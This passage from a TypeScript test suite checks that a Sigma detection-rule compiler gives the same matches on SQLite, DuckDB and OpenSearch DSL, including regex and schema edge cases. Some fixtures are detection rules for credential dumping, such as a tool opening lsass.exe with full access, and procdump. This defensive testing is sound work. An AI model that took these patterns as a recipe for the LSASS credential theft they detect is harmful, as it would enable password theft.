      await dk.loadEvents(events);
      dsl.loadEvents(events);

      const sqBatch = sq.evaluateBatch(sqRules);
      const dkBatch = await dk.evaluateBatch(dkRules);
      const dslBatch = dsl.evaluateBatch(dslRules);

      assert.equal(sqBatch.totalRules, 30);
      assert.equal(dkBatch.totalRules, 30);
      assert.equal(dslBatch.totalRules, 30);

      for (const r of sqRules) {
        const sUids = [...(sqBatch.matchesByRuleId[r.ruleId] ?? [])].sort();
        const dUids = [...(dkBatch.matchesByRuleId[r.ruleId] ?? [])].sort();
        const oUids = [...(dslBatch.matchesByRuleId[r.ruleId] ?? [])].sort();
        assert.deepEqual(dUids, sUids, `DuckDB batch mismatch on ${r.ruleId}`);
        assert.deepEqual(oUids, sUids, `OpenSearch DSL batch mismatch on ${r.ruleId}`);
      }
    } finally {
      sq.close();
      dk.close();
    }
  });

  it('handles missing, null, undefined, and empty event_uid identically across single and batch paths on 3 engines', async () => {
    const edgeEvents: OcsfEventRecord[] = [
      {
        event_uid: 'ev-valid-uid',
        logsource_product: 'windows',
        logsource_category: 'process_creation',
        process_cmd_line: 'cmd.exe /c edge-probe',
      },
      {
        event_uid: '',
        logsource_product: 'windows',
        logsource_category: 'process_creation',
        process_cmd_line: 'cmd.exe /c edge-probe',
      },
      {
        event_uid: null,
        logsource_product: 'windows',
        logsource_category: 'process_creation',
        process_cmd_line: 'cmd.exe /c edge-probe',
      },
      {
        event_uid: undefined,
        logsource_product: 'windows',
        logsource_category: 'process_creation',
        process_cmd_line: 'cmd.exe /c edge-probe',
      },
      {
        logsource_product: 'windows',
        logsource_category: 'process_creation',
        process_cmd_line: 'cmd.exe /c edge-probe',
      },
      {
        event_uid: 'ev-nonmatch',
        logsource_product: 'windows',
        logsource_category: 'process_creation',
        process_cmd_line: 'cmd.exe /c benign',
      },
    ];

    const probeYaml = `
title: Event UID Edge Check
id: rule-uid-edge-01
logsource:
  product: windows
  category: process_creation
detection:
  sel:
    CommandLine|contains: 'edge-probe'
  condition: sel
`;
    const partnerYaml = `
title: Partner Batch Check
id: rule-uid-edge-02
logsource:
  product: windows
  category: process_creation
detection:
  sel:
    CommandLine|contains: 'benign'
  condition: sel
`;

    const cSq1 = compileSigmaRule(probeYaml, { targetDialect: 'sqlite' });
    const cSq2 = compileSigmaRule(partnerYaml, { targetDialect: 'sqlite' });
    const cDk1 = compileSigmaRule(probeYaml, { targetDialect: 'duckdb' });
    const cDk2 = compileSigmaRule(partnerYaml, { targetDialect: 'duckdb' });
    const cDsl1 = compileSigmaRule(probeYaml, { targetDialect: 'opensearch_dsl' });
    const cDsl2 = compileSigmaRule(partnerYaml, { targetDialect: 'opensearch_dsl' });

    const sq = new SqliteSigmaEngine();
    const dk = await DuckDbSigmaEngine.create({ threads: 1 });
    const dsl = new InMemoryOpenSearchDslEngine();
    try {
      sq.loadEvents(edgeEvents);
      await dk.loadEvents(edgeEvents);
      dsl.loadEvents(edgeEvents);

      const sqSingle = sq.evaluateRule(cSq1);
      const dkSingle = await dk.evaluateRule(cDk1);
      const dslSingle = dsl.evaluateRule(cDsl1);

      assert.equal(sqSingle.matchedCount, 5);
      assert.equal(dkSingle.matchedCount, 5);
      assert.equal(dslSingle.matchedCount, 5);

      const expectedUids = ['', 'ev-valid-uid'];
      assert.deepEqual([...sqSingle.matchedEventUids].sort(), expectedUids);
      assert.deepEqual([...dkSingle.matchedEventUids].sort(), expectedUids);
      assert.deepEqual([...dslSingle.matchedEventUids].sort(), expectedUids);

      // Multi-rule batch path (CASE WHEN chunking) must match single-rule evaluation identically
      const sqBatch = sq.evaluateBatch([cSq1, cSq2]);
      const dkBatch = await dk.evaluateBatch([cDk1, cDk2]);
      const dslBatch = dsl.evaluateBatch([cDsl1, cDsl2]);

      assert.deepEqual([...(sqBatch.matchesByRuleId['rule-uid-edge-01'] ?? [])].sort(), expectedUids);
      assert.deepEqual([...(dkBatch.matchesByRuleId['rule-uid-edge-01'] ?? [])].sort(), expectedUids);
      assert.deepEqual([...(dslBatch.matchesByRuleId['rule-uid-edge-01'] ?? [])].sort(), expectedUids);
      assert.deepEqual(sqBatch.matchesByRuleId['rule-uid-edge-02'], ['ev-nonmatch']);
      assert.deepEqual(dkBatch.matchesByRuleId['rule-uid-edge-02'], ['ev-nonmatch']);
      assert.deepEqual(dslBatch.matchesByRuleId['rule-uid-edge-02'], ['ev-nonmatch']);
    } finally {
      sq.close();
      dk.close();
    }
  });

  it('supports evaluateOpenSearchDslOnEvent with 2-arg backward compatibility and 3-arg custom eval context', () => {
    const compiledDefault = compileSigmaRuleToOpenSearchDsl(`
title: Default 2-Arg Eval
logsource:
  product: windows
detection:
  sel:
    SourceIp|cidr: '192.0.2.0/24'
    HasFullTrust: 'true'
  condition: sel
`);
    assert.equal(compiledDefault.valid, true);
    assert.ok(compiledDefault.compiledQueryJson);

    const matchingEvent = {
      logsource_product: 'windows',
      src_ip: '192.0.2.42',
      unmapped: { HasFullTrust: 'true' },
    };
    const missEvent = {
      logsource_product: 'windows',
      src_ip: '198.51.100.42',
      unmapped: { HasFullTrust: 'true' },
    };

    // 2-arg backward-compatible invocation
    assert.equal(evaluateOpenSearchDslOnEvent(compiledDefault.compiledQueryJson, matchingEvent), true);
    assert.equal(evaluateOpenSearchDslOnEvent(compiledDefault.compiledQueryJson, missEvent), false);

    // 3-arg custom context: custom ipColumns, unmappedPrefix, and shared regexCache
    const regexCache = new Map<string, RegExp>();
    const customDsl = {
      bool: {
        must: [
          { term: { custom_ip: '192.0.2.0/24' } },
          { term: { 'ext.CustomTag': { value: 'allowed', case_insensitive: true } } },
          { wildcard: { process_cmd_line: { value: '*probe*', case_insensitive: true } } },
          { regexp: { process_name: { value: '.*cmd\\.exe', flags: 'NONE', case_insensitive: true } } },
        ],
      },
    };
    const customEvent = {
      custom_ip: '192.0.2.88',
      ext: { CustomTag: 'ALLOWED' },
      process_cmd_line: 'run PROBE now',
      process_name: 'C:\\Windows\\System32\\cmd.exe',
    };

    // Without custom_ip in ipColumns and custom unmappedPrefix, the 2-arg call does NOT match CIDR or ext.CustomTag
    assert.equal(evaluateOpenSearchDslOnEvent(customDsl, customEvent), false);
    assert.equal(
      evaluateOpenSearchDslOnEvent(customDsl, customEvent, {
        ipColumns: new Set(['custom_ip']),
        unmappedPrefix: 'ext',
        regexCache,
      }),
      true,
    );
    assert.equal(regexCache.size, 2);
    assert.ok(regexCache.has('wc:i:*probe*'));
    assert.ok(regexCache.has('rx:i:.*cmd\\.exe'));
  });

  it('separates un-collided source_image, target_image, and extended OCSF columns across 3 engines', async () => {
    const extEvents: OcsfEventRecord[] = [
      makeEvent({
        event_uid: 'ext-access-hit',
        logsource_category: 'process_creation',
        event_code: '10',
        process_name: 'C:\\Windows\\System32\\svchost.exe',
        source_image: 'C:\\Tools\\dumper.exe',
        target_image: 'C:\\Windows\\System32\\lsass.exe',
        integrity_level: 'High',
        granted_access: '0x1FFFFF',
      }),
      makeEvent({
        event_uid: 'ext-access-wrong-col',
        logsource_category: 'process_creation',
        event_code: '10',
        process_name: 'C:\\Tools\\dumper.exe',
        source_image: 'C:\\Windows\\System32\\svchost.exe',
        target_image: 'C:\\Windows\\System32\\notepad.exe',
      }),
    ];

    const accessYaml = `
title: Un-Collided SourceImage And TargetImage
id: ext-uncollided-01
logsource:
  product: windows
  category: process_access
detection:
  sel:
    SourceImage|endswith: '\\dumper.exe'
    TargetImage|endswith: '\\lsass.exe'
    IntegrityLevel: 'High'
    GrantedAccess: '0x1FFFFF'
  condition: sel
`;

    const cSq = compileSigmaRule(accessYaml, { targetDialect: 'sqlite' });
    const cDk = compileSigmaRule(accessYaml, { targetDialect: 'duckdb' });
    const cDsl = compileSigmaRule(accessYaml, { targetDialect: 'opensearch_dsl' });
    assert.ok(cSq.referencedColumns.includes('source_image'));
    assert.ok(cSq.referencedColumns.includes('target_image'));
    assert.equal(cSq.referencedColumns.includes('process_name'), false);

    const sq = new SqliteSigmaEngine();
    const dk = await DuckDbSigmaEngine.create({ threads: 1 });
    const dsl = new InMemoryOpenSearchDslEngine();
    try {
      sq.loadEvents(extEvents);
      await dk.loadEvents(extEvents);
      dsl.loadEvents(extEvents);
      assert.deepEqual(sq.evaluateRule(cSq).matchedEventUids, ['ext-access-hit']);
      assert.deepEqual((await dk.evaluateRule(cDk)).matchedEventUids, ['ext-access-hit']);
      assert.deepEqual(dsl.evaluateRule(cDsl).matchedEventUids, ['ext-access-hit']);
    } finally {
      sq.close();
      dk.close();
    }
  });

  it('evaluates custom SigmaSchemaRegistry extraColumns and unmapped fields with 3-engine parity', async () => {
    const customRegistry = createDefaultSchemaRegistry().extend({
      id: 'org-parity-v1',
      extraColumns: [
        { name: 'tenant_tier', type: 'integer' },
        { name: 'egress_ip', type: 'ip' },
      ],
      fieldMappings: {
        TenantTier: 'tenant_tier',
        EgressIp: 'egress_ip',
      },
      unmappedFields: ['CustomVendorTag'],
    });

    const ruleYaml = `
title: Custom Schema Registry Parity
id: custom-schema-parity-01
logsource:
  product: windows
  category: process_creation
detection:
  sel:
    TenantTier|gte: 2
    EgressIp|cidr: '198.51.100.0/24'
    CustomVendorTag|contains: 'flagged'
  condition: sel
`;

    const cSq = compileSigmaRule(ruleYaml, { targetDialect: 'sqlite', schemaRegistry: customRegistry });
    const cDk = compileSigmaRule(ruleYaml, { targetDialect: 'duckdb', schemaRegistry: customRegistry });
    const cDsl = compileSigmaRule(ruleYaml, { targetDialect: 'opensearch_dsl', schemaRegistry: customRegistry });
    assert.equal(cSq.valid, true, cSq.errors.join('; '));
    assert.equal(cDk.valid, true, cDk.errors.join('; '));
    assert.equal(cDsl.valid, true, cDsl.errors.join('; '));

    const customEvents: OcsfEventRecord[] = [
      makeEvent({
        event_uid: 'cust-hit',
        tenant_tier: 3,
        egress_ip: '198.51.100.77',
        CustomVendorTag: 'alert-flagged-01',
      }),
      makeEvent({
        event_uid: 'cust-low-tier',
        tenant_tier: 1,
        egress_ip: '198.51.100.77',
        CustomVendorTag: 'alert-flagged-01',
      }),
    ];

    const sq = new SqliteSigmaEngine({ schemaRegistry: customRegistry });
    const dk = await DuckDbSigmaEngine.create({ threads: 1, schemaRegistry: customRegistry });
    const dsl = new InMemoryOpenSearchDslEngine({ schemaRegistry: customRegistry });
    try {
      sq.loadEvents(customEvents);
      await dk.loadEvents(customEvents);
      dsl.loadEvents(customEvents);
      assert.deepEqual(sq.evaluateRule(cSq).matchedEventUids, ['cust-hit']);
      assert.deepEqual((await dk.evaluateRule(cDk)).matchedEventUids, ['cust-hit']);
      assert.deepEqual(dsl.evaluateRule(cDsl).matchedEventUids, ['cust-hit']);
    } finally {
      sq.close();
      dk.close();
    }
  });

  it('evaluates quantifier (2 of sel*) and parenthesized condition precedence identically across 3 engines', async () => {
    const quantYaml = `
title: Quantifier Precedence Parity
id: quant-prec-01
logsource:
  product: windows
  category: process_creation
detection:
  sel_1:
    Image|endswith: '\\powershell.exe'
  sel_2:
    CommandLine|contains: '-NoProfile'
  sel_3:
    User: 'alice'
  filter_benign:
    HostName: 'SAFE-HOST'
  condition: 2 of sel_* and not filter_benign
`;
    const cSq = compileSigmaRule(quantYaml, { targetDialect: 'sqlite' });
    const cDk = compileSigmaRule(quantYaml, { targetDialect: 'duckdb' });
    const cDsl = compileSigmaRule(quantYaml, { targetDialect: 'opensearch_dsl' });
    assert.equal(cSq.valid, true);
    assert.equal(cDk.valid, true);
    assert.equal(cDsl.valid, true);

    assert.deepEqual(sqliteEngine.evaluateRule(cSq).matchedEventUids, ['ev-psh-enc-offset0']);
    assert.deepEqual((await duckEngine.evaluateRule(cDk)).matchedEventUids, ['ev-psh-enc-offset0']);
    assert.deepEqual(dslEngine.evaluateRule(cDsl).matchedEventUids, ['ev-psh-enc-offset0']);
  });

  it('preserves LEGACY_29COL_OCSF_PROFILE compatibility across SQLite, DuckDB, and OpenSearch DSL', async () => {
    const legacyRegistry = new (await import('../src/index.js')).SigmaSchemaRegistry(LEGACY_29COL_OCSF_PROFILE);
    const legacyYaml = `
title: Legacy 29-Col Compatibility
id: legacy-29-01
logsource:
  product: windows
  category: process_creation
detection:
  sel:
    SourceImage|endswith: '\\procdump.exe'
    IntegrityLevel|contains: 'High'
  condition: sel
`;

    const cSq = compileSigmaRule(legacyYaml, { targetDialect: 'sqlite', schemaRegistry: legacyRegistry });
    const cDk = compileSigmaRule(legacyYaml, { targetDialect: 'duckdb', schemaRegistry: legacyRegistry });
    const cDsl = compileSigmaRule(legacyYaml, { targetDialect: 'opensearch_dsl', schemaRegistry: legacyRegistry });
    assert.equal(cSq.valid, true, cSq.errors.join('; '));
    assert.ok(cSq.referencedColumns.includes('process_name'));
    assert.ok(cSq.referencedColumns.includes('raw_message'));

    const legacyEvents: OcsfEventRecord[] = [
      makeEvent({
        event_uid: 'leg-hit',
        process_name: 'C:\\Tools\\procdump.exe',
        raw_message: 'IntegrityLevel=High',
      }),
    ];

    const sq = new SqliteSigmaEngine({ schemaRegistry: legacyRegistry });
    const dk = await DuckDbSigmaEngine.create({ threads: 1, schemaRegistry: legacyRegistry });
    const dsl = new InMemoryOpenSearchDslEngine({ schemaRegistry: legacyRegistry });
    try {
      sq.loadEvents(legacyEvents);
      await dk.loadEvents(legacyEvents);
      dsl.loadEvents(legacyEvents);
      assert.deepEqual(sq.evaluateRule(cSq).matchedEventUids, ['leg-hit']);
      assert.deepEqual((await dk.evaluateRule(cDk)).matchedEventUids, ['leg-hit']);
      assert.deepEqual(dsl.evaluateRule(cDsl).matchedEventUids, ['leg-hit']);
    } finally {
      sq.close();
      dk.close();
    }
  });

  it('rejects invalid compiled rules, invalid DSL objects, and unsupported DSL nodes with SigmaError', async () => {
    const invalidSqliteRule = compileSigmaRule('not: valid: yaml: [', { targetDialect: 'sqlite' });
    assert.equal(invalidSqliteRule.valid, false);
    assert.throws(
      () => sqliteEngine.evaluateRule(invalidSqliteRule),
      (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_SIGMA_EVAL_INVALID_RULE),
    );

    const invalidDuckRule = compileSigmaRule('not: valid: yaml: [', { targetDialect: 'duckdb' });
    await assert.rejects(
      () => duckEngine.evaluateRule(invalidDuckRule),
      (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_SIGMA_EVAL_INVALID_RULE),
    );

    assert.throws(
      () =>
        dslEngine.evaluateRule({
          valid: false,
          ruleId: 'bad-dsl-01',
          title: 'Bad DSL',
          errors: ['ERR_SIGMA_SCHEMA_VALIDATION: bad rule'],
        }),
      (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_SIGMA_EVAL_INVALID_DSL),
    );
    assert.throws(
      () =>
        dslEngine.evaluateRule({
          valid: true,
          ruleId: 'missing-dsl-01',
          title: 'Missing DSL',
          errors: [],
        }),
      (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_SIGMA_EVAL_INVALID_DSL),
    );
    assert.throws(
      () =>
        dslEngine.evaluateRule({
          valid: true,
          isCorrelation: true,
          ruleId: 'corr-missing-eval',
          title: 'Missing Corr Eval',
          errors: [],
        }),
      (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_SIGMA_EVAL_INVALID_DSL),
    );

    assert.throws(
      () => evaluateOpenSearchDslOnEvent({ script: { source: 'doc["x"].value' } }, { x: 'y' }),
      (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_SIGMA_UNSUPPORTED_DSL_NODE),
    );
  });

  it('keeps dist/**/*.d.ts free of @duckdb/node-api leaks across NodeNext and Bundler without optional DuckDB installed', async () => {
    const realLoader: NonNullable<DuckDbSigmaEngineOptions['moduleLoader']> = () =>
      import('@duckdb/node-api');
    const customEngine = await DuckDbSigmaEngine.create({ threads: 1, moduleLoader: realLoader });
    customEngine.close();

    const repoRoot = process.cwd();
    const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'jsigma-dts-noopt-'));
    try {
      const nmDir = path.join(tmpRoot, 'node_modules');
      const pkgDir = path.join(nmDir, '@j-tech-sa', 'sigma');
      const typesDir = path.join(nmDir, '@types');
      fs.mkdirSync(pkgDir, { recursive: true });
      fs.mkdirSync(typesDir, { recursive: true });

      fs.copyFileSync(path.join(repoRoot, 'package.json'), path.join(pkgDir, 'package.json'));
      fs.cpSync(path.join(repoRoot, 'dist'), path.join(pkgDir, 'dist'), { recursive: true });

      for (const dep of ['yaml', 'zod']) {
        fs.symlinkSync(path.join(repoRoot, 'node_modules', dep), path.join(nmDir, dep), 'dir');
      }
      fs.symlinkSync(
        path.join(repoRoot, 'node_modules', '@types', 'node'),
        path.join(typesDir, 'node'),
        'dir',
      );

      fs.writeFileSync(
        path.join(tmpRoot, 'package.json'),
        JSON.stringify({ name: 'dts-consumer-check', private: true, type: 'module' }, null, 2),
        'utf8',
      );
      fs.writeFileSync(
        path.join(tmpRoot, 'check.ts'),
        `
import { compileSigmaRule, type SigmaSchemaProfile } from '@j-tech-sa/sigma';
import { createDefaultSchemaRegistry } from '@j-tech-sa/sigma/core';
import { defineSigmaDialectPlugin } from '@j-tech-sa/sigma/dialects';
import {
  DuckDbSigmaEngine,
  type DuckDbNodeApiModuleLike,
  type DuckDbSigmaEngineOptions,
} from '@j-tech-sa/sigma/duckdb';

const opts: DuckDbSigmaEngineOptions = {
  allowInMemory: true,
  dbPath: ':memory:',
  moduleLoader: async (): Promise<DuckDbNodeApiModuleLike> => {
    throw new Error('optional duckdb not installed');
  },
};
const profile: SigmaSchemaProfile = createDefaultSchemaRegistry().getProfile();
void compileSigmaRule;
void defineSigmaDialectPlugin;
void DuckDbSigmaEngine;
void opts;
void profile;
`,
        'utf8',
      );

      const tscBin = path.join(repoRoot, 'node_modules', 'typescript', 'bin', 'tsc');
      for (const [label, moduleMode] of [
        ['nodenext', 'NodeNext'],
        ['bundler', 'Bundler'],
      ] as const) {
        const tsconfigPath = path.join(tmpRoot, `tsconfig.${label}.json`);
        fs.writeFileSync(
          tsconfigPath,
          JSON.stringify(
            {
              compilerOptions: {
                target: 'ES2023',
                module: moduleMode === 'NodeNext' ? 'NodeNext' : 'ESNext',
                moduleResolution: moduleMode,
                strict: true,
                noEmit: true,
                skipLibCheck: false,
                types: ['node'],
              },
              include: ['check.ts'],
            },
            null,
            2,
          ),
          'utf8',
        );
        execFileSync(process.execPath, [tscBin, '-p', tsconfigPath], {
          cwd: tmpRoot,
          encoding: 'utf8',
          stdio: 'pipe',
        });
      }
    } finally {
      fs.rmSync(tmpRoot, { recursive: true, force: true });
    }
  });

  it('P0-7: fails closed with ERR_SIGMA_DIALECT_MISMATCH on plugin or unknown targetDialect / sqlFallbackDialect', () => {
    const simpleYaml = `
title: Dialect Guard Check
id: p0-7-dialect-guard-01
logsource:
  product: windows
  category: process_creation
detection:
  sel:
    Image|endswith: '\\\\cmd.exe'
  condition: sel
`;
    const validatedRule: SigmaDetectionRule = {
      title: 'Dialect Guard Check',
      id: 'p0-7-dialect-guard-01',
      logsource: { product: 'windows', category: 'process_creation' },
      detection: {
        sel: { 'Image|endswith': '\\cmd.exe' },
        condition: 'sel',
      },
    };

    for (const badDialect of [
      'splunk_spl',
      'sentinel_kql',
      'qradar_aql',
      'unknown_dialect',
      '',
      null,
    ]) {
      const res = compileSigmaRule(simpleYaml, {
        targetDialect: badDialect as unknown as SigmaTargetDialect,
      });
      assert.equal(res.valid, false);
      assert.equal(res.sql, '');
      assert.match(res.errors[0] ?? '', /^ERR_SIGMA_DIALECT_MISMATCH:/);

      const viaLegacyOpt = compileSigmaRuleToSql(simpleYaml, {
        dialect: badDialect as unknown as SigmaTargetDialect,
      });
      assert.equal(viaLegacyOpt.valid, false);
      assert.match(viaLegacyOpt.errors[0] ?? '', /^ERR_SIGMA_DIALECT_MISMATCH:/);

      assert.throws(
        () =>
          compileValidatedDetectionRule(validatedRule, {
            targetDialect: badDialect as unknown as SigmaTargetDialect,
          }),
        (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_SIGMA_DIALECT_MISMATCH),
      );
    }

    for (const badFallback of ['opensearch_dsl', 'splunk_spl', 'bogus', null]) {
      const res = compileSigmaRule(simpleYaml, {
        targetDialect: 'opensearch_dsl',
        sqlFallbackDialect: badFallback as unknown as SqlDialect,
      });
      assert.equal(res.valid, false);
      assert.match(res.errors[0] ?? '', /^ERR_SIGMA_DIALECT_MISMATCH:/);

      assert.throws(
        () =>
          compileValidatedDetectionRule(validatedRule, {
            targetDialect: 'opensearch_dsl',
            sqlFallbackDialect: badFallback as unknown as SqlDialect,
          }),
        (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_SIGMA_DIALECT_MISMATCH),
      );
    }
  });

  it('P0-5 & P1-6: flags mid-pattern (?x) and RE2 >1000 bounded quantifiers while preserving leading (?x)', () => {
    const leadingReport = inspectRegexCompatibility('(?x)SECRET\\s+TOKEN # comment');
    assert.equal(leadingReport.re2Compatible, true);
    assert.equal(leadingReport.luceneCompatible, true);

    const leadingWithModReport = inspectRegexCompatibility('(?i)(?x)SECRET # comment');
    assert.equal(leadingWithModReport.re2Compatible, true);
    assert.equal(leadingWithModReport.luceneCompatible, true);

    // Mid-pattern and scoped (?x:...) must fail closed on duckdb & opensearch_dsl
    for (const midExt of [
      'foo(?x)bar',
      'foo(?imsx)bar',
      'foo(?imsx-x)bar',
      '(?x:foo bar)',
      '(?i)foo(?x:bar)',
    ]) {
      const rep = inspectRegexCompatibility(midExt);
      assert.equal(rep.re2Compatible, false, midExt);
      assert.equal(rep.luceneCompatible, false, midExt);
      assert.ok(rep.issues.some((iss) => iss.kind === 'extended_mode_flag'), midExt);

      assert.throws(
        () => assertRegexEngineCompatibility(midExt, 'duckdb'),
        (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_SIGMA_REGEX_UNSUPPORTED_RE2),
      );
      assert.throws(
        () => assertRegexEngineCompatibility(midExt, 'opensearch_dsl'),
        (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_SIGMA_REGEX_UNSUPPORTED_LUCENE),
      );
    }

    // Escaped, char-class, and # comment occurrences under leading (?x) are ignored cleanly
    assert.equal(inspectRegexCompatibility('[(?x)]').re2Compatible, true);
    assert.equal(inspectRegexCompatibility('\\(?x\\)').re2Compatible, true);
    assert.equal(inspectRegexCompatibility('(?x)# (?x) comment\nfoo').re2Compatible, true);

    // P1-6: RE2 repetition cap > 1000
    for (const overRep of ['a{1001}', 'a{1,1001}', 'a{1,10000}', 'a{1001,}']) {
      const rep = inspectRegexCompatibility(overRep);
      assert.equal(rep.re2Compatible, false, overRep);
      assert.equal(rep.luceneCompatible, true, overRep);
      assert.ok(
        rep.issues.some(
          (iss) => iss.kind === 're2_quantifier_limit' && iss.unsupportedTargets.includes('duckdb'),
        ),
        overRep,
      );
      assert.throws(
        () => assertRegexEngineCompatibility(overRep, 'duckdb'),
        (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_SIGMA_REGEX_UNSUPPORTED_RE2),
      );

      const reYaml = `
title: RE2 Quantifier Limit
logsource:
  product: windows
detection:
  sel:
    CommandLine|re: ${JSON.stringify(overRep)}
  condition: sel
`;
      const dkRes = compileSigmaRule(reYaml, { targetDialect: 'duckdb' });
      assert.equal(dkRes.valid, false, overRep);
      const sqStrict = compileSigmaRule(reYaml, {
        targetDialect: 'sqlite',
        strictRegexCompatibility: true,
      });
      assert.equal(sqStrict.valid, false, overRep);

      if (overRep === 'a{1001,}') {
        assert.match(dkRes.errors[0] ?? '', /^ERR_SIGMA_REGEX_UNSUPPORTED_RE2:/);
        assert.match(sqStrict.errors[0] ?? '', /^ERR_SIGMA_REGEX_UNSUPPORTED_RE2:/);
        const sqNonStrict = compileSigmaRule(reYaml, { targetDialect: 'sqlite' });
        assert.equal(sqNonStrict.valid, true, sqNonStrict.errors.join('; '));
        assert.ok(
          sqNonStrict.regexCompatibilityWarnings?.some((w) => w.kind === 're2_quantifier_limit'),
        );
      } else {
        // Security ReDoS rejections take precedence over RE2 limit during rule compilation
        assert.match(dkRes.errors[0] ?? '', /^ERR_SIGMA_REGEX_REDOS_REJECTED:/);
        assert.match(sqStrict.errors[0] ?? '', /^ERR_SIGMA_REGEX_REDOS_REJECTED:/);
      }
    }

    assert.equal(inspectRegexCompatibility('a{1000}').re2Compatible, true);
    assert.equal(inspectRegexCompatibility('a{1,1000}').re2Compatible, true);
    assert.equal(inspectRegexCompatibility('a{1,}').re2Compatible, true);

    // Possessive quantifier after {1,1001}+ must still report BOTH issues
    const bothIssues = inspectRegexCompatibility('a{1,1001}+');
    assert.ok(bothIssues.issues.some((iss) => iss.kind === 're2_quantifier_limit'));
    assert.ok(bothIssues.issues.some((iss) => iss.kind === 'possessive_quantifier'));
  });

  it('P1-2 & P1-7: translates multiline (?m)^...$ cleanly and validates expanded Lucene JS regex length at compile time', async () => {
    const mlSecret = translatePcreToLuceneRegexp('(?m)^SECRET$', []);
    assert.equal(mlSecret.lucenePattern, '(.*\n)?SECRET(\n.*)?');
    assert.equal(mlSecret.caseInsensitive, false);

    const mlWild = translatePcreToLuceneRegexp('(?m)^foo.*bar$', []);
    assert.equal(mlWild.lucenePattern, '(.*\n)?foo.*bar(\n.*)?');

    // \A and \z remain string anchors even under (?m)
    const strAnchors = translatePcreToLuceneRegexp('(?m)\\ASECRET\\z', []);
    assert.equal(strAnchors.lucenePattern, 'SECRET');

    const mlRuleSecret = `
title: Multiline Line Anchor Secret
id: p1-2-ml-secret
logsource:
  product: windows
detection:
  sel:
    Message|re: '(?m)^SECRET$'
  condition: sel
`;
    const mlRuleModFlag = `
title: Multiline Modifier Flag Secret
id: p1-2-ml-mod
logsource:
  product: windows
detection:
  sel:
    Message|re|m: '^SECRET$'
  condition: sel
`;
    const mlRuleWild = `
title: Multiline Line Anchor With Wildcard
id: p1-2-ml-wild
logsource:
  product: windows
detection:
  sel:
    Message|re: '(?m)^foo.*bar$'
  condition: sel
`;

    const mlEvents: OcsfEventRecord[] = [
      makeEvent({ event_uid: 'ml-hit-lines', raw_message: 'Line1\nSECRET\nLine3' }),
      makeEvent({ event_uid: 'ml-hit-single', raw_message: 'SECRET' }),
      makeEvent({ event_uid: 'ml-miss-prefix', raw_message: 'Line1\nXSECRET\nLine3' }),
      makeEvent({ event_uid: 'ml-miss-suffix', raw_message: 'SECRETARY' }),
      makeEvent({ event_uid: 'ml-hit-wild', raw_message: 'Line1\nfoo123bar\nLine3' }),
      makeEvent({ event_uid: 'ml-miss-wild', raw_message: 'Line1\nxfoo123bar\nLine3' }),
    ];

    const sq = new SqliteSigmaEngine();
    const dk = await DuckDbSigmaEngine.create({ threads: 1 });
    const dsl = new InMemoryOpenSearchDslEngine();
    try {
      sq.loadEvents(mlEvents);
      await dk.loadEvents(mlEvents);
      dsl.loadEvents(mlEvents);

      for (const [yaml, expected] of [
        [mlRuleSecret, ['ml-hit-lines', 'ml-hit-single']],
        [mlRuleModFlag, ['ml-hit-lines', 'ml-hit-single']],
        [mlRuleWild, ['ml-hit-wild']],
      ] as const) {
        const cSq = compileSigmaRule(yaml, { targetDialect: 'sqlite' });
        const cDk = compileSigmaRule(yaml, { targetDialect: 'duckdb' });
        const cDsl = compileSigmaRule(yaml, { targetDialect: 'opensearch_dsl' });
        assert.equal(cSq.valid, true, cSq.errors.join('; '));
        assert.equal(cDk.valid, true, cDk.errors.join('; '));
        assert.equal(cDsl.valid, true, cDsl.errors.join('; '));

        assert.deepEqual([...sq.evaluateRule(cSq).matchedEventUids].sort(), [...expected].sort());
        assert.deepEqual([...(await dk.evaluateRule(cDk)).matchedEventUids].sort(), [...expected].sort());
        assert.deepEqual([...dsl.evaluateRule(cDsl).matchedEventUids].sort(), [...expected].sort());
      }
    } finally {
      sq.close();
      dk.close();
    }

    // P1-7: Compile-time parity for '.' -> '[\s\S]' expansion > 1000
    const dots170Yaml = `
title: Expanded Dots Exceed 1000
logsource:
  product: windows
detection:
  sel:
    CommandLine|re: ${JSON.stringify('.'.repeat(170))}
  condition: sel
`;
    const dslDots170 = compileSigmaRule(dots170Yaml, { targetDialect: 'opensearch_dsl' });
    assert.equal(dslDots170.valid, false);
    assert.match(dslDots170.errors[0] ?? '', /^ERR_SIGMA_REGEX_REDOS_REJECTED:/);
    assert.throws(
      () => translatePcreToLuceneRegexp('.'.repeat(167), []),
      (err: unknown) => isSigmaError(err, SIGMA_ERROR_CODES.ERR_SIGMA_REGEX_REDOS_REJECTED),
    );
    // Boundary: 166 * 6 = 996 <= 1000 compiles and evaluates cleanly
    const dots166 = compileSigmaRule(
      `
title: Expanded Dots 166 Boundary
logsource:
  product: windows
detection:
  sel:
    CommandLine|re: ${JSON.stringify('.'.repeat(166))}
  condition: sel
`,
      { targetDialect: 'opensearch_dsl' },
    );
    assert.equal(dots166.valid, true, dots166.errors.join('; '));
  });

  it('P1-4: honors logsourceColumns (incl. null omission, subcategory IN, numeric eventCode) and omitLogsourcePredicates across all 6 dialects', async () => {
    // 1. Minimal Windows SecurityEvent profile without logsource_product / logsource_category columns
    const securityEventProfile: SigmaSchemaProfile = {
      id: 'windows-security-event-v1',
      description: 'Windows SecurityEvent flat schema with integer EventID',
      columns: ['event_uid', 'EventID', 'Channel', 'script_block', 'raw_message'],
      numericColumns: new Set(['EventID']),
      ipColumns: new Set(),
      keywordSearchColumns: ['raw_message'],
      logsourceColumns: {
        product: null,
        category: null,
        eventCode: 'EventID',
      },
      fieldMappings: new Map([
        ['eventid', { column: 'EventID', fieldType: 'integer', canonicalField: 'EventID' }],
        ['channel', { column: 'Channel', fieldType: 'string', canonicalField: 'Channel' }],
        ['scriptblocktext', { column: 'script_block', fieldType: 'string', canonicalField: 'script_block' }],
